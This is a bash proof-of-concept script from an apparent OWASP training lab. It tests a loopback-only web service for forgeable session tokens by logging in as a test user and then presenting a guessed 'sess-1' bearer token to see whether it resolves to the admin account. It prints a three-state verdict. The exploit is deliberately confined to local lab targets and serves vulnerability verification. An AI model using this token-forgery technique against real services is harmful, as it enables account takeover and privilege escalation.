#!/usr/bin/env bash
# ARES OWASP Lab 003: single-target three-state PoC (spec "Single-target three-state PoC").
#
# Usage: poc_target.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced      (exit 0)  a forged sess-1 token resolves to the admin account
#   not_reproduced  (exit 1)  no side effect, and the service is still reachable
#   inconclusive    (exit 2)  target unreachable, crashed or timed out, or bad arguments
# Diagnostics go to stderr. Benign PoC only; loopback targets only (RoE allowlist).
# The full reproduce+fix demo stays in poc.sh, which is unchanged.
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "poc_target: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
req -o /dev/null -X POST "$BASE/api/login" -H 'Content-Type: application/json' \
  -d '{"email":"mallory@acme.test","password":"mallory-pw"}' || verdict inconclusive
ATTACK=$(req "$BASE/api/me" -H 'Authorization: Bearer sess-1') || verdict inconclusive
echo "$ATTACK" | grep -q '"role":"admin"' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
